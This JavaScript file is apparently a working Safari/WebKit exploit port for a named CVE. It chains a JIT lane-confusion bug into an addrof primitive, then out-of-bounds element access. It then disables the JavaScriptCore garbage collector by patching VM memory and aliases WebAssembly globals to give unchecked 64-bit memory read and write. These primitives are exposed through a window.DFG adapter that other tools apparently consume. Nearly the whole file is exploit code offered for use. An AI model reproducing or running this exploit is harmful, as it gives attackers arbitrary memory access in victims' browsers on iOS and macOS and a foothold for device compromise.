/* dfg-arw.js -- CVE-2026-132519 / WebKit bug 328108 main-thread port.
 *
 * Adapted from Safari-27.2.1-arw/ARW.js
 *   https://github.com/0xbadbeeef/Safari-27.2.1-arw
 *   Copyright (c) 2026 deadb33f, MIT License (see THIRD_PARTY_NOTICES.md).
 * The exploitation core is unchanged: FTL for-in EnumeratorPutByVal lane
 * confusion gives
 * addrof through a prefilled victim BigInt, then a Wasm portable-binding
 * alias gives check-free read64/write64.  This file wraps the core in one
 * IIFE, replaces every bare postMessage with an injected logger, and exposes
 * a small fail-closed adapter under window.DFG.
 *
 * The module is one-shot per realm: GC disable and the Wasm alias are
 * permanent for that JSC VM, so call start() once after a paint yield and
 * reload the page on failure.  No old fake-window API (retarget/restorePtr)
 * is emulated.
 */
(function (global) {
  'use strict';

  var TLC = 200000, GROW = 1200000;
  var MARKER = 0x1234567890abcdefn;
  /* wasm: (global (mut i64) (i64.const MARKER)) + set/get exports.
     Exporting the mutable global forces BindingMode::Portable: every tier
     dereferences instance -> slot[0].m_pointer -> value. */
  var WASM_G = new Uint8Array([0,97,115,109,1,0,0,0,1,9,2,96,1,126,0,96,0,1,126,3,3,2,0,1,6,14,1,126,1,66,239,155,175,133,137,207,149,154,18,11,7,17,3,1,103,3,0,3,115,101,116,0,0,3,103,101,116,0,1,10,13,2,6,0,32,0,36,0,11,4,0,35,0,11]);

  var cvt = new ArrayBuffer(8), cf = new Float64Array(cvt),
      cu = new BigUint64Array(cvt);
  function f2b(f) { cf[0] = f; return cu[0]; }
  function b2f(b) { cu[0] = b; return cf[0]; }
  function id() { return this; }
  function hx(n) { return '0x' + n.toString(16); }

  var logFn = null, started = false, logBuf = null;
  function rawEmit(level, msg) {
    try { if (typeof logFn === 'function') logFn(String(level), String(msg)); }
    catch (e) {}
  }
  /* Buffer diagnostics during the exploit: the stage logger allocates DOM /
     URL objects, and a GC between the victim block and the array-geometry
     scan moves the arrays out of OOB reach.  Flush once start() settles. */
  function emit(level, msg) {
    if (logBuf !== null) { logBuf.push([String(level), String(msg)]); return; }
    rawEmit(level, msg);
  }
  function note(s) {
    var t = String(s), lvl = 'log';
    if (t.slice(0, 3) === '[+]') lvl = 'ok';
    else if (t.slice(0, 3) === '[-]') lvl = 'fail';
    else if (t.slice(0, 3) === '[m]' || t.slice(0, 3) === '[*]') lvl = 'info';
    emit(lvl, t);
  }

  var x = null, B = null, hitS = -1;
  var arrs = null, idxVa = 0n, V_a = null, V_b = null;
  var anAq = 0n, anchorV = null, vbButG = 0, wf = null, laneOn = false;
  var wgOn = false, wgA = null, wgB = null, ASet = null, BGet = null,
      BSet = null;

  function doBootstrap() {
    try {
      function wf(o, x, src) {
        for (var p in o) { var w = src[p]; if (w !== undefined) id.call(x)[p] = w; }
      }
      function rf(o, x) { var r = 0; for (var p in o) r = id.call(x)[p]; return r; }

      /* victim block: [x][b0..b3][pad][anchorV][x2][early arrays] */
      var x = { k: 1 };
      var b0 = 2n ** 64n, b1 = 2n ** 64n, b2 = 2n ** 64n, b3 = 2n ** 64n;
      var LENPAT = b2f(0x0000006400000064n);
      var pad = { p0: 1.5, p1: LENPAT };
      var anchorV = { a: null, z: LENPAT };
      for (var i = 0; i < 6; i++) anchorV['q' + i] = i;
      var x2 = { k: 7 };
      /* Lane cells are dense-element plain objects with the same cell size
         class as x, so they allocate from the same arena as x instead of the
         JSArray cell arena whose placement relative to x is a fresh-process
         lottery (the old NO-ARRAYS failure on 27.2.1).  Each object gets
         Double indexed storage just like [1.5,...]; assign twice to defeat
         copy-on-write on the elements butterfly. */
      var arrs = [];
      for (var i = 0; i < 64; i++) {
        var a = { k: 1 };
        a[0] = 1.5; a[1] = 1.5; a[2] = 2.5; a[3] = 3.5;
        a[4] = 4.5; a[5] = 5.5; a[6] = 6.5; a[7] = 7.5;
        a[0] = 1.5;
        arrs.push(a);
      }
      var PLANTVAL = b2f(0x0000ffffffffffffn);

      function Base() { return x; }
      for (var i = 0; i < 150; ++i) { class C extends Base { #m() { } } new C(); }
      Object.defineProperty(x, 'k', { value: 1, writable: true, enumerable: true, configurable: false });

      wf({ k: 9 }, x, { k: 1 });
      var empty = {};
      for (var i = 0; i < TLC; ++i) {
        wf(empty, x, empty);
        rf({}, x);
        if ((i & 1023) === 0) wf({ k: 9 }, x, { k: PLANTVAL });
      }
      var st = Date.now();
      while (Date.now() - st < 600) { }

      for (var i = 0; i < GROW; ++i)
        Object.defineProperty(x, 'p' + i, { value: 1000 + i, writable: true, enumerable: true, configurable: true });
      function protoHit(o) { return o.hasOwnProperty; }
      for (var i = 0; i < 8; ++i) protoHit(x);

      var PATTERN = 0xfffe000000000005n;
      var hitS = -1, B = null;
      for (var s = 3; s <= 60; s += 2) {
        wf(x, x, { ['p' + (s - 1)]: 5 });
        if (x['p' + (s - 1)] === 5) { note('LANE-DIED at s=' + s); return null; }
        if (((b0 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b0; break; }
        if (((b1 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b1; break; }
        if (((b2 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b2; break; }
        if (((b3 >> 64n) & 0xffffffffffffffffn) === PATTERN) { hitS = s; B = b3; break; }
      }
      if (hitS < 0) { note('NO-HIT swept 3..60'); return null; }
      function addrof(T) {
        wf(x, x, { ['p' + (hitS - 1)]: T });
        return (B >> 64n) & 0xffffffffffffffffn;
      }

      function tagless(p) { return p & 0x00ffffffffffffffn; }
      var xAraw = addrof(x), anA = addrof(anchorV), x2A = addrof(x2);
      var xA = tagless(xAraw);
      note('BOOT hitS=' + hitS + ' addrof(x)=' + hx(xAraw) + ' anchorV=' + hx(anA) + ' x2=' + hx(x2A));
      if (!(xA >= 0x100000000n && xA < 0x0001000000000000n)) {
        note('ADDROF-FAIL (x not in heap range)'); return null;
      }

      /* a confused put of a double must land as bits + 2^49 */
      wf(x, x, { ['p' + (hitS - 1)]: PLANTVAL });
      var enc = (B >> 64n) & 0xffffffffffffffffn;
      if (enc !== 0x0002ffffffffffffn) {
        note('[-] double-encoding check failed: slot=0x' + enc.toString(16));
        return null;
      }

      /* three consecutive dense-element objects above x within OOB reach:
         [V_a][mid][V_b].  They share x's cell size class; find any three
         with equal spacing (the object cell allocation size). */
      var vaA = 0n, midA = 0n, vbA = 0n, V_a = null, midArr = null, V_b = null;
      var stride = 0n;
      var cand = [];
      for (var i = 0; i < 64; ++i) {
        var ac = tagless(addrof(arrs[i]));
        if (ac > xA + 64n && ac < xA + 16n + 8n * BigInt(GROW - 2))
          cand.push({ a: ac, arr: arrs[i] });
      }
      for (var ci = 0; ci < cand.length && !V_b; ++ci) {
        for (var cj = 0; cj < cand.length && !V_b; ++cj) {
          var d1 = cand[cj].a - cand[ci].a;
          if (d1 < 16n || d1 > 256n) continue;
          for (var ck = 0; ck < cand.length; ++ck) {
            if (cand[ck].a === cand[cj].a + d1) {
              vaA = cand[ci].a; V_a = cand[ci].arr;
              midA = cand[cj].a; midArr = cand[cj].arr;
              vbA = cand[ck].a; V_b = cand[ck].arr;
              stride = d1;
              break;
            }
          }
        }
      }
      if (!V_a || !midArr || !V_b) {
        var g = '';
        for (var i = 0; i < 64; i += 8) g += i + ':' + (tagless(addrof(arrs[i])) - xA) + ' ';
        note('NO-ARRAYS deltas=' + g);
        return null;
      }
      var plantTarget = vbA - 8n, laneTarget = vaA + 8n, x2Target = vbA + 8n;
      var plantDelta = plantTarget - xA - 24n,
          laneDelta = laneTarget - xA - 24n,
          x2Delta = x2Target - xA - 24n;
      if ((plantDelta % 8n) !== 0n || (laneDelta % 8n) !== 0n ||
          (x2Delta % 8n) !== 0n) {
        note('IDX-ALIGN-FAIL ' + plantDelta + ',' + laneDelta + ',' + x2Delta);
        return null;
      }
      var iPlant = plantDelta / 8n, iLane = laneDelta / 8n, iX2 = x2Delta / 8n;
      if (iPlant < 1n || iLane < 1n || iX2 < 1n || iX2 >= BigInt(GROW)) {
        note('IDX-FAIL ' + iPlant + ',' + iLane + ',' + iX2);
        return null;
      }
      var idxVa = iLane + 1n;
      note('ARRAYS V_a=' + hx(vaA) + ' mid=' + hx(midA) + ' V_b=' + hx(vbA) +
           ' stride=' + stride + ' iLane=' + iLane);

      /* critical window: precomputed values, no allocations */
      var wval = b2f(anA);
      var fval = b2f(x2A);
      var fval2 = b2f(x2A + 8n);
      var plantSrc = { ['p' + iPlant]: PLANTVAL };
      var x2Src = { ['p' + iX2]: x2 };
      var laneSrc = { ['p' + iLane]: V_b };
      var SENT1 = f2b(1.5);
      wf(x, x, plantSrc);                     // plant a valid fake header at vbA-8
      wf(x, x, laneSrc);                      // lane: aim V_a at V_b's cell
      var s2 = 0, vbQ = 0n;
      for (;;) {
        var q2 = f2b(V_a[1]);
        if (q2 !== SENT1 && q2 > 0x100000000n && q2 < 0x0001000000000000n &&
            (q2 & 7n) === 0n) {
          vbQ = q2;
          break;
        }
        if (++s2 >= 6) break;
        wf(x, x, plantSrc);
        wf(x, x, laneSrc);
      }
      if (!vbQ) {
        note('[-] lane/plant not verified (V_a[1]=0x' + f2b(V_a[1]).toString(16) +
             ' after ' + (s2 + 1) + ' tries)');
        return null;
      }
      laneOn = true;
      var vbButReal = vbQ;                    // V_b's real butterfly, pre-overwrite
      wf(x, x, x2Src);                        // store 1: aim V_b at x2
      var s1 = 0;
      for (;;) {
        var qb = f2b(V_a[1]);
        if (qb !== vbQ && qb !== SENT1) break;
        if (++s1 >= 6) break;
        wf(x, x, x2Src);
      }
      if (f2b(V_a[1]) === vbQ || f2b(V_a[1]) === SENT1) {
        note('[-] store1 never landed (V_a[1]=0x' + f2b(V_a[1]).toString(16) +
             ' after ' + (s1 + 1) + ' tries)');
        return null;
      }
      var hdrD = V_b[0];
      var bfD = V_b[1];
      V_b[1] = wval;                          // WRITE: x2.butterfly = anchorV address
      var bfW = V_b[1];
      var kD = V_b[2];
      V_a[1] = fval2;
      var t0 = V_b[0];
      V_a[1] = fval;                          // park V_b back at x2
      var r1 = V_a[1];
      var wOK = (bfW === wval);
      var t0OK = (t0 === wval);
      var r1OK = (r1 === fval);
      if (!wOK || !t0OK || !r1OK) {
        note('[-] window verification failed (w=' + wOK + ' t=' + t0OK + ' r=' + r1OK + ')');
        return null;
      }

      return { x: x, B: B, hitS: hitS, arrs: arrs, idxVa: idxVa,
               V_a: V_a, V_b: V_b, anA: anA, anchorV: anchorV, xA: xA,
               x2A: x2A, wf: wf, vbButReal: vbButReal, g1A: 0 };
    } catch (err) {
      note('EXC ' + err);
      return null;
    }
  }

  function addrof(T) {
    wf(x, x, { ['p' + (hitS - 1)]: T });
    return (B >> 64n) & 0xffffffffffffffffn;
  }

  /* V_a's butterfly stays parked on &V_b for good (the GC is dead, nothing
     moves), so reads/writes are plain double-element ops. */
  function lane() {
    if (!laneOn) { wf(x, x, { ['p' + (idxVa - 1n)]: V_b }); laneOn = true; }
  }

  /* JIT aliasing barrier: keeps the DFG/FTL from hoisting the GetButterfly(V_b)
     load out of loops that also store into V_a's indexed storage. The branch
     chain is deliberately opaque -- do not simplify it. */
  var _bj = 0;
  function jitBarrier() {
    var n = (_bj++) & 63; var s = n;
    if (n === 0) s += 1;
    if (n === 1) s += 2;
    if (n === 2) s += 3;
    if (n === 3) s += 4;
    if (n === 4) s += 5;
    if (n === 5) s += 6;
    if (n === 6) s += 7;
    if (n === 7) s += 8;
    if (n === 8) s += 9;
    if (n === 9) s += 10;
    if (n === 10) s += 11;
    if (n === 11) s += 12;
    if (n === 12) s += 13;
    if (n === 13) s += 14;
    if (n === 14) s += 15;
    if (n === 15) s += 16;
    if (n === 16) s += 17;
    if (n === 17) s += 18;
    if (n === 18) s += 19;
    if (n === 19) s += 20;
    if (n === 20) s += 21;
    if (n === 21) s += 22;
    if (n === 22) s += 23;
    if (n === 23) s += 24;
    if (n === 24) s += 25;
    if (n === 25) s += 26;
    if (n === 26) s += 27;
    if (n === 27) s += 28;
    if (n === 28) s += 29;
    if (n === 29) s += 30;
    if (n === 30) s += 31;
    if (n === 31) s += 32;
    if (n === 32) s += 33;
    if (n === 33) s += 34;
    if (n === 34) s += 35;
    if (n === 35) s += 36;
    if (n === 36) s += 37;
    if (n === 37) s += 38;
    if (n === 38) s += 39;
    if (n === 39) s += 40;
    if (n === 40) s += 41;
    if (n === 41) s += 42;
    if (n === 42) s += 43;
    if (n === 43) s += 44;
    if (n === 44) s += 45;
    if (n === 45) s += 46;
    if (n === 46) s += 47;
    if (n === 47) s += 48;
    if (n === 48) s += 49;
    if (n === 49) s += 50;
    if (n === 50) s += 51;
    if (n === 51) s += 52;
    if (n === 52) s += 53;
    if (n === 53) s += 54;
    if (n === 54) s += 55;
    if (n === 55) s += 56;
    if (n === 56) s += 57;
    if (n === 57) s += 58;
    if (n === 58) s += 59;
    if (n === 59) s += 60;
    if (n === 60) s += 61;
    if (n === 61) s += 62;
    if (n === 62) s += 63;
    if (n === 63) s += 64;
    return (s & 7) === 99 ? 1 : 0;   // always 0 -- keeps the chain live
  }

  var cvtN = new ArrayBuffer(8), cfN = new Float64Array(cvtN),
      cuN = new Uint32Array(cvtN);
  function b2fN(n) { cuN[0] = n >>> 0; cuN[1] = Math.floor(n / 4294967296); return cfN[0]; }

  function read64(addr) {
    var A = (typeof addr === 'bigint') ? addr : BigInt(addr);
    if (wgOn) { ASet(A); return BigInt.asUintN(64, BGet()); }
    var aN = Number(A);
    if (!Number.isSafeInteger(aN) || aN < 0) return 0n;
    lane();
    /* element k of an aim at addr-8k reads exactly *(addr); each k bounds-checks
       against a different qword, and the header load must stay inside the
       target's own 16K page */
    for (var k = 0; k < 100; k++) {
      if (((aN - 8 * k - 8) >>> 14) !== (aN >>> 14)) break;
      V_a[1] = b2fN(aN - 8 * k);
      jitBarrier();
      var v = V_b[k];
      if (v !== undefined) return f2b(v);
    }
    return 0n;
  }

  function write64(addr, val) {
    var A = (typeof addr === 'bigint') ? addr : BigInt(addr);
    var V = (typeof val === 'bigint') ? val : BigInt(val);
    if (wgOn) { ASet(A); BSet(V); return true; }
    var T = Number(A);
    if (!Number.isSafeInteger(T) || T < 0) return false;
    return writeK(T, V);
  }

  /* a store at T needs a bounds-check anchor qword at T-8k-8 whose both halves
     exceed k (or whose upper half does, for NaN-boxed qwords) */
  function anchorOk(q, k) {
    var hi = Number(q >> 32n);
    var lo = Number(q & 0xffffffffn);
    var loSigned = lo >= 0x80000000 ? lo - 0x100000000 : lo;
    return hi > k && loSigned > k;
  }

  function writeK(T, valBig) {
    lane();
    for (var ri = 0; ri < 2; ri++) {
      var relaxed = (ri === 1);
      for (var k = 0; k <= 6; k++) {
        if (((T - 8 * k - 8) >>> 14) !== (T >>> 14)) break;
        var aA = BigInt(T - 8 * k - 8);
        V_a[1] = b2f(aA);
        jitBarrier();
        var q = V_b[0];
        if (q !== q || q === undefined) { V_a[1] = b2f(aA - 8n); jitBarrier(); q = V_b[1]; }
        if (q === q && q !== undefined) {
          var qb = f2b(q);
          if (anchorOk(qb, k) || (relaxed && (qb >> 32n) > BigInt(k))) {
            V_a[1] = b2f(BigInt(T - 8 * k));
            jitBarrier();
            V_b[k] = b2f(valBig);
            return true;
          }
        }
      }
    }
    return false;
  }

  /* ---- GC disable: clear Heap::m_isSafeToCollect (byte 1 of the qword at
     VM+0x358, reached through VM's embedded Heap; VM = globalThis+0x10 ->
     JSGlobalObject, +0x38 -> VM). These three JSC layout constants are engine
     structure, not phone/build offsets -- identical across iOS and macOS 27.2.1 */
  function disableGC() {
    lane();
    var GLOBALTHIS_GO = 0x10n, GO_VM = 0x38n, VM_SAFECOLL = 0x358n,
        VM_SAFECOLL_SHIFT = 8n;
    var g1 = addrof(globalThis);
    var p10 = read64(g1 + GLOBALTHIS_GO);
    var p10c = p10 & 0x00ffffffffffffffn;
    if (!(p10c > 0x100000000n && p10c < 0x0001000000000000n)) {
      note('[-] JSGlobalObject pointer not found at globalThis+0x' +
           GLOBALTHIS_GO.toString(16) + ' -- got ' + hx(p10));
      return false;
    }
    var vm = read64(p10 + GO_VM);
    var vmc = vm & 0x00ffffffffffffffn;
    if (!(vmc > 0x100000000n && vmc < 0x0001000000000000n)) {
      note('[-] VM pointer not found at JSGlobalObject+0x' + GO_VM.toString(16) +
           ' -- got ' + hx(vm));
      return false;
    }
    var gcq = read64(vm + VM_SAFECOLL);
    if (((gcq >> VM_SAFECOLL_SHIFT) & 0xffn) !== 1n) {
      note('[*] m_isSafeToCollect already clear -- GC was already disabled');
      return true;
    }
    if (!writeK(Number(vm + VM_SAFECOLL), gcq & ~(0xffn << VM_SAFECOLL_SHIFT))) {
      note('[-] no anchor for the m_isSafeToCollect clear write');
      return false;
    }
    var chk2 = read64(vm + VM_SAFECOLL);
    var cleared = ((chk2 >> VM_SAFECOLL_SHIFT) & 0xffn) === 0n;
    note(cleared ? '[+] gc disabled ' : '[-] failed to clear m_isSafeToCollect');
    return cleared;
  }

  /* ---- the wasm portable-binding alias ----
     Two instances of WASM_G. A's slot-pointer field is overwritten with the
     address of B's slot-pointer field:
         A.set(addr) -> *(B.slotPtr) = addr      B.get() -> *(addr)
         B.set(v)    -> *(addr) = v              (check-free read64/write64) */
  function initGlobals() {
    var gmod = new WebAssembly.Module(WASM_G);
    wgA = new WebAssembly.Instance(gmod);
    wgB = new WebAssembly.Instance(gmod);
    if (wgA.exports.get() !== MARKER || wgB.exports.get() !== MARKER) {
      note('[-] wasm globals do not hold MARKER -- module mismatch');
      return false;
    }
    /* verified addrof: flush the victim BigInt's digit with a sentinel first;
       the target's put only counts if the digit moved off the sentinel */
    var ADSENT = { ads: 1 };
    function addrofV(T) {
      for (var t = 0; t < 6; t++) {
        wf(x, x, { ['p' + (hitS - 1)]: ADSENT });
        var sd = (B >> 64n) & 0xffffffffffffffffn;
        wf(x, x, { ['p' + (hitS - 1)]: T });
        var d = (B >> 64n) & 0xffffffffffffffffn;
        if (d !== sd && d !== 0n) return d;
      }
      return 0n;
    }
    var sentA = addrofV(anchorV);
    if (sentA !== anAq) {
      note('[-] addrof lane stale: addrofV(anchorV)=' + hx(sentA) + ' but anAq=' + hx(anAq));
      return false;
    }
    var aA = addrofV(wgA), bA = addrofV(wgB);
    var aAc = aA & 0x00ffffffffffffffn, bAc = bA & 0x00ffffffffffffffn;
    if (!(aAc >= 0x100000000n && aAc < 0x0001000000000000n) || (aAc & 0x3fffn) === 0n ||
        !(bAc >= 0x100000000n && bAc < 0x0001000000000000n) || (bAc & 0x3fffn) === 0n) {
      note('[-] wasm instance addrof implausible (aA=' + hx(aA) + ' bA=' + hx(bA) + ')');
      return false;
    }
    note('[m] wasm instances: A=' + hx(aA) + ' B=' + hx(bA));

    /* locate A's slot-pointer offset by alias-and-test: point A's candidate
       field at B's field value and call A.get() -- only the real offset makes
       A's global read through B's slot pointer. No candidate pointer is ever
       dereferenced from JS. */
    var MAGIC_A = 0x12340001n, MAGIC_B = 0x12340002n;
    wgA.exports.set(MAGIC_A);
    wgB.exports.set(MAGIC_B);
    if (wgA.exports.get() !== MAGIC_A || wgB.exports.get() !== MAGIC_B) {
      note('[-] wasm global set/get mismatch');
      return false;
    }
    function raw0(addr) {
      V_a[1] = b2f(addr);
      jitBarrier();
      var v = V_b[0];
      return (v === undefined) ? undefined : f2b(v);
    }
    function dstore(addr, valBig) {
      V_a[1] = b2f(addr);
      jitBarrier();
      V_b[0] = b2f(valBig);
    }
    var slotOff = -1, pB = 0n;
    var cands = [0x168];
    for (var o = 0x100; o <= 0x200; o += 8) if (o !== 0x168) cands.push(o);
    for (var ci = 0; ci < cands.length; ci++) {
      var off = cands[ci];
      var offB = BigInt(off);
      var origA = raw0(aA + offB);
      if (origA === undefined) continue;
      var pBc = raw0(bA + offB);
      if (pBc === undefined) continue;
      var pBcc = pBc & 0x00ffffffffffffffn;
      if (!(pBcc >= 0x100000000n && pBcc < 0x0001000000000000n) || (pBcc & 7n) !== 0n) continue;
      dstore(aA + offB, pBc);
      if (wgA.exports.get() === MAGIC_B) { slotOff = off; pB = pBc; break; }
      dstore(aA + offB, origA);
    }
    if (slotOff < 0) {
      var d = [];
      for (var off2 = 0; off2 <= 0x200; off2 += 8) d.push(read64(aA + BigInt(off2)).toString(16));
      note('[-] no wasm slot offset found (alias-and-test) -- dump: ' + d.join(','));
      return false;
    }
    note('[m] portable-binding slot at instance offset ' + slotOff);

    dstore(aA + BigInt(slotOff), bA + BigInt(slotOff));
    if (raw0(aA + BigInt(slotOff)) !== bA + BigInt(slotOff)) {
      note('[-] alias write failed at offset ' + slotOff);
      return false;
    }
    if (wgA.exports.get() !== pB) {
      note('[-] alias verification failed: A.get()=' + hx(wgA.exports.get()) + ' expected ' + hx(pB));
      return false;
    }
    if (wgB.exports.get() !== MAGIC_B) {
      note('[-] instance B disturbed by the alias write');
      return false;
    }
    wgA.exports.set(pB);
    if (wgB.exports.get() !== MAGIC_B) { note('[-] wasm read64 failed at B value cell'); return false; }
    wgB.exports.set(0xcafebabe1234n);
    wgA.exports.set(pB);
    var wchk = wgB.exports.get();
    wgB.exports.set(MARKER);
    if (wchk !== 0xcafebabe1234n) {
      note('[-] wasm write64 failed: got ' + hx(wchk));
      return false;
    }

    ASet = wgA.exports.set; BGet = wgB.exports.get; BSet = wgB.exports.set;
    wgOn = true;

    /* stability soak: the alias must hold under load */
    function read64L(addr) {
      for (var k = 0; k < 100; k++) {
        if (((addr - 8n * BigInt(k) - 8n) >> 14n) !== (addr >> 14n)) break;
        V_a[1] = b2f(addr - 8n * BigInt(k));
        jitBarrier();
        var v = V_b[k];
        if (v !== undefined) return f2b(v);
      }
      return 0n;
    }
    ASet(pB);
    var expectV = BGet();
    var bad = -1;
    for (var i = 0; i < 20000; i++) {
      ASet(pB);
      if (BGet() !== expectV && bad < 0) bad = i;
      BSet(expectV);
      if (wgA.exports.get() !== pB && bad < 0) bad = i;
      if ((i & 1023) === 1023 && bad < 0 &&
          (read64L(aA + BigInt(slotOff)) !== bA + BigInt(slotOff) ||
           read64L(bA + BigInt(slotOff)) !== pB)) bad = i;
      if (bad >= 0 && i - bad > 50) break;
    }
    if (bad >= 0) {
      note('[-] wasm alias unstable under load (first bad round ' + bad + ')');
      wgOn = false;
      return false;
    }
    note('[+] wasm globals aliased -- read64/write64 are check-free wasm calls');
    return true;
  }

  function runARW() {
    var ST = doBootstrap();
    if (!ST) return null;
    x = ST.x; B = ST.B; hitS = ST.hitS; arrs = ST.arrs; idxVa = ST.idxVa;
    V_a = ST.V_a; V_b = ST.V_b; anAq = ST.anA; anchorV = ST.anchorV;
    wf = ST.wf; vbButG = Number(ST.vbButReal);
    if (!Number.isSafeInteger(vbButG) || vbButG === 0 || (vbButG & 7) !== 0) {
      note('[-] V_b butterfly capture failed: ' + hx(ST.vbButReal)); return null;
    }
    if (!disableGC()) return null;
    lane();
    if (!initGlobals()) {
      note('[-] wasm alias failed -- aborting (read64/write64 are the goal)');
      return null;
    }
    return { ready: true, hitS: hitS, xA: ST.xA };
  }

  /* ---- adapter conversion policy (fail closed) ------------------------- */
  function toAddr(a) {
    var n;
    try {
      if (typeof a === 'bigint') n = a;
      else if (typeof a === 'number') {
        if (!Number.isSafeInteger(a) || a < 0) return null;
        n = BigInt(a);
      } else if (typeof a === 'string' && /^(?:0x[0-9a-f]+|[0-9]+)$/i.test(a)) {
        n = BigInt(a);
      } else return null;
    } catch (e) { return null; }
    /* arm64e MTE pointers carry an allocation tag in the top byte; accept
       them instead of rejecting every tagged pointer on Air. */
    if (n <= 0n || n > 0xffffffffffffffffn) return null;
    return n;
  }

  function toQword(q) {
    try {
      var v;
      if (typeof q === 'bigint') v = q;
      else if (typeof q === 'number') {
        if (!Number.isSafeInteger(q)) return null;
        v = BigInt(q);
      } else if (typeof q === 'string' && /^-?(?:0x[0-9a-f]+|[0-9]+)$/i.test(q)) {
        v = BigInt(q);
      } else return null;
      return BigInt.asUintN(64, v);
    } catch (e) { return null; }
  }

  /* One-shot per realm.  opts.log(level, text) receives bounded diagnostics. */
  function start(opts) {
    if (started) { rawEmit('fail', 'DFG.start already called in this realm'); return null; }
    started = true;
    opts = opts || {};
    logFn = (typeof opts.log === 'function') ? opts.log : null;
    logBuf = [];
    function flush() {
      var b = logBuf;
      logBuf = null;
      if (b) for (var i = 0; i < b.length; i++) rawEmit(b[i][0], b[i][1]);
    }
    emit('info', 'DFG start begin');
    var st = null;
    try { st = runARW(); } catch (e) {
      emit('fail', 'DFG start threw: ' + String(e && e.stack || e).slice(0, 500));
      flush();
      return null;
    }
    if (!st || !st.ready) {
      emit('fail', 'DFG start failed');
      flush();
      return null;
    }

    function addrofBig(o) {
      var c;
      try { c = addrof(o); } catch (e) { throw new Error('addrof failed: ' + e); }
      if (typeof c !== 'bigint') c = BigInt(c);
      if (c <= 0n || c > 0xffffffffffffffffn) throw new Error('addrof out of range');
      return c;
    }

    function read64Any(a) {
      var n = toAddr(a);
      if (n === null) return null;
      try {
        var v = read64(n);
        return (typeof v === 'bigint') ? BigInt.asUintN(64, v) : null;
      } catch (e) { return null; }
    }

    function write64Any(a, q) {
      var n = toAddr(a), v = toQword(q);
      if (n === null || v === null) return false;
      try { return write64(n, v) !== false; } catch (e) { return false; }
    }

    /* The lane-confusion addrof is only reliable while its optimized wf()
       loop is live; after the rows finish, JIT tiering can turn it into a
       stale constant, breaking window.sys / Halfboard / filebrowser.  Capture
       an object carrier's butterfly now (while the lane works) and use a
       plain element store + read64Any for the adapter's addrof thereafter. */
    var stableAddrof = null;
    try {
      var acar = [{}, {}, {}, {}];
      acar[0] = {};
      var acc = addrof(acar);
      var acb = read64(acc + 8n);
      var amark = {};
      acar[0] = amark;
      var araw = read64(acb);
      var alane = addrof(amark);
      emit('info', '[m] stable addrof raw=' + hx(araw) + ' lane=' + hx(alane));
      if (araw > 0n && araw === alane) {
        stableAddrof = function (o) {
          acar[0] = o;
          return read64(acb);
        };
        emit('ok', '[+] stable addrof carrier ready');
      } else {
        emit('fail', '[-] stable addrof mismatch -- keeping lane addrof');
      }
    } catch (e) {
      emit('fail', '[-] stable addrof failed: ' + e);
    }
    function stableAddrofBig(o) {
      var c;
      try { c = stableAddrof(o); } catch (e) { throw new Error('addrof failed: ' + e); }
      if (typeof c !== 'bigint') c = BigInt(c);
      if (c <= 0n || c > 0xffffffffffffffffn) throw new Error('addrof out of range');
      return c;
    }

    var api = {
      ready: true,
      mode: 'dfg',
      addrof: stableAddrof ? stableAddrofBig : addrofBig,
      read64Any: read64Any,
      write64Any: write64Any,
      read64: function (a) { return read64Any(a); },
      write64: function (a, q) { return write64Any(a, q); },
      read32: function (a) {
        var n = toAddr(a);
        if (n === null) return null;
        var q = read64Any(n & ~7n);
        if (q === null) return null;
        return Number((q >> ((n & 4n) * 8n)) & 0xffffffffn);
      },
      write32: function (a, val) {
        var n = toAddr(a);
        if (n === null) return false;
        var v;
        if (typeof val === 'number' && Number.isInteger(val)) v = val >>> 0;
        else if (typeof val === 'bigint') v = Number(BigInt.asUintN(32, val));
        else return false;
        var base = n & ~7n, sh = (n & 4n) * 8n;
        var q = read64Any(base);
        if (q === null) return false;
        var mask = 0xffffffffn << sh;
        var nq = (q & ~mask) | ((BigInt(v) << sh) & mask);
        return write64Any(base, nq);
      },
      fakeobj: function (_cell) {
        throw new Error('fakeobj not implemented in DFG adapter (fail-closed)');
      },
      status: function () {
        return { ready: true, mode: 'dfg', hitS: st.hitS, xA: st.xA };
      }
    };
    emit('info', 'DFG ready hitS=' + st.hitS + ' xA=' + hx(st.xA));
    flush();
    return api;
  }

  global.DFG = { start: start, version: 1, mode: 'dfg', ready: false };
})(typeof window !== 'undefined' ? window : this);
